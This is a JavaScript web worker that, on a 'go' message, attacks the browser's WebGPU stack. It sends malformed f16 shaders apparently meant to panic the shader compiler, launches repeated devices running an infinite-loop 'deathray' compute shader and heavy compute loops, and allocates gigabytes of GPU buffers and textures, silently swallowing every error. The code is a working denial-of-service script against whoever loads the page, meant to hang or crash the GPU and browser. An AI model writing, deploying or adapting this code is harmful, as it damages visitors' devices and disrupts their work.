'use strict';

const DEATHRAY_COMPUTE = `
@group(0) @binding(0) var<storage, read_write> data : array<vec4f>;
@compute @workgroup_size(1) fn main() {
    for (var i: u32 = 0u; i < 1u;) {
        data[i + 1u] = data[i];
    }
}
`;

const DEATHRAY_VERTEX = `
@group(0) @binding(0) var<storage, read> data : array<vec4f>;
@vertex fn vs(@builtin(vertex_index) vi: u32) -> @builtin(position) vec4f {
    var p = array<vec2f, 4>(vec2f(-1.0, -1.0), vec2f(1.0, -1.0), vec2f(-1.0, 1.0), vec2f(1.0, 1.0));
    return vec4f(p[vi] + vec2f(data[0].x * 0.0), 0.0, 1.0);
}
@fragment fn fs() -> @location(0) vec4f {
    return vec4f(1.0, 0.0, 0.0, 1.0);
}
`;

const HEAVY_COMPUTE = `
@group(0) @binding(0) var<storage, read_write> data : array<vec4f>;
@compute @workgroup_size(64) fn main(@builtin(global_invocation_id) gid: vec3u) {
    var x: u32 = gid.x;
    for (var i: u32 = 0u; i < 4096u; i = i + 1u) {
        for (var j: u32 = 0u; j < 4096u; j = j + 1u) {
            x = (x * 1664525u + 1013904223u) ^ bitcast<u32>(data[(i + j) % 4u].x);
            data[(i + j) % 4u].x = bitcast<f32>(x);
        }
    }
}
`;

const F16_CODES = [
    'enable f16;\nconst x: f16 = f16(65520i);\nconst y: i32 = i32(x);\n@compute @workgroup_size(1) fn main() { let z = y; }',
    'enable f16;\nconst a: vec2f = vec2f(2147483647i, 2147483647i);\nconst b: vec2<f16> = vec2<f16>(a);\n@compute @workgroup_size(1) fn main() { let z = b; }'
];

async function nagaPanic() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter();
    } catch (e) {
        return;
    }
    if (!adapter) return;

    const features = adapter.features ? Array.from(adapter.features) : [];
    let device = null;
    if (features.indexOf('shader-f16') !== -1) {
        try {
            device = await adapter.requestDevice({ requiredFeatures: ['shader-f16'] });
        } catch (e) {}
    }
    if (!device) {
        try {
            device = await adapter.requestDevice();
        } catch (e) {
            return;
        }
    }

    device.lost.catch(function () {});
    for (let i = 0; i < F16_CODES.length; i++) {
        try {
            device.createShaderModule({ code: F16_CODES[i] });
        } catch (e) {}
    }
}

async function deathrayDevice() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
    } catch (e) {
        return;
    }
    if (!adapter) return;

    let device;
    try {
        device = await adapter.requestDevice();
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

    try {
        const buffer = device.createBuffer({
            size: 64,
            usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST
        });

        let computePipe = null;
        try {
            const mod = device.createShaderModule({ code: DEATHRAY_COMPUTE });
            computePipe = await device.createComputePipelineAsync({
                layout: 'auto',
                compute: { module: mod, entryPoint: 'main' }
            });
        } catch (e) {}

        let heavyPipe = null;
        try {
            const mod = device.createShaderModule({ code: HEAVY_COMPUTE });
            heavyPipe = await device.createComputePipelineAsync({
                layout: 'auto',
                compute: { module: mod, entryPoint: 'main' }
            });
        } catch (e) {}

        let renderPipe = null;
        try {
            const mod = device.createShaderModule({ code: DEATHRAY_VERTEX });
            renderPipe = device.createRenderPipeline({
                layout: 'auto',
                vertex: { module: mod, entryPoint: 'vs' },
                fragment: {
                    module: mod,
                    entryPoint: 'fs',
                    targets: [{ format: 'rgba8unorm' }]
                },
                primitive: { topology: 'triangle-strip' }
            });
        } catch (e) {}

        let cbg = null;
        if (computePipe) {
            try {
                cbg = device.createBindGroup({
                    layout: computePipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        let hbg = null;
        if (heavyPipe) {
            try {
                hbg = device.createBindGroup({
                    layout: heavyPipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        let rbg = null;
        if (renderPipe) {
            try {
                rbg = device.createBindGroup({
                    layout: renderPipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        if (computePipe && cbg) {
            for (let q = 0; q < 128; q++) {
                try {
                    const enc = device.createCommandEncoder();
                    const pass = enc.beginComputePass();
                    pass.setPipeline(computePipe);
                    pass.setBindGroup(0, cbg);
                    pass.dispatchWorkgroups(64);
                    pass.end();
                    device.queue.submit([enc.finish()]);
                } catch (e) {}
            }
        }

        if (heavyPipe && hbg) {
            for (let q = 0; q < 16; q++) {
                try {
                    const enc = device.createCommandEncoder();
                    const pass = enc.beginComputePass();
                    pass.setPipeline(heavyPipe);
                    pass.setBindGroup(0, hbg);
                    pass.dispatchWorkgroups(256);
                    pass.end();
                    device.queue.submit([enc.finish()]);
                } catch (e) {}
            }
        }

        if (renderPipe && rbg) {
            try {
                const tex = device.createTexture({
                    size: [64, 64, 1],
                    format: 'rgba8unorm',
                    usage: GPUTextureUsage.RENDER_ATTACHMENT
                });
                const enc = device.createCommandEncoder();
                const pass = enc.beginRenderPass({
                    colorAttachments: [{
                        view: tex.createView(),
                        loadOp: 'clear',
                        storeOp: 'store',
                        clearValue: { r: 0, g: 0, b: 0, a: 1 }
                    }]
                });
                pass.setPipeline(renderPipe);
                pass.setBindGroup(0, rbg);
                pass.draw(4);
                pass.end();
                device.queue.submit([enc.finish()]);
            } catch (e) {}
        }
    } catch (e) {}
}

async function gpuMemoryHog() {
    let adapter;
    try {
        adapter = await navigator.gpu.requestAdapter();
    } catch (e) {
        return;
    }
    if (!adapter) return;

    let device;
    try {
        device = await adapter.requestDevice();
    } catch (e) {
        return;
    }

    device.lost.catch(function () {});
    const keep = [];
    const maxSize = Math.min((device.limits && device.limits.maxBufferSize) || 268435456, 1024 * 1024 * 1024);

    for (let i = 0; i < 512; i++) {
        if (device.lost) break;
        try {
            keep.push(device.createBuffer({
                size: maxSize,
                usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST
            }));
        } catch (e) {}
        if ((i & 7) === 0) await new Promise(function (r) { setTimeout(r, 0); });
    }

    for (let i = 0; i < 128; i++) {
        if (device.lost) break;
        try {
            keep.push(device.createTexture({
                size: [4096, 4096, 1],
                format: 'rgba8unorm',
                usage: GPUTextureUsage.TEXTURE_BINDING | GPUTextureUsage.COPY_DST | GPUTextureUsage.RENDER_ATTACHMENT
            }));
        } catch (e) {}
        if ((i & 3) === 0) await new Promise(function (r) { setTimeout(r, 0); });
    }

    self._gpuKeep = (self._gpuKeep || []).concat(keep);
}

self.onmessage = function (event) {
    if (event.data !== 'go') return;
    if (!navigator.gpu) return;

    try { nagaPanic(); } catch (e) {}

    for (let d = 0; d < 8; d++) {
        deathrayDevice();
    }

    for (let i = 0; i < 3; i++) {
        gpuMemoryHog();
    }

    setInterval(function () {
        for (let d = 0; d < 2; d++) {
            deathrayDevice();
        }
    }, 1000);
};
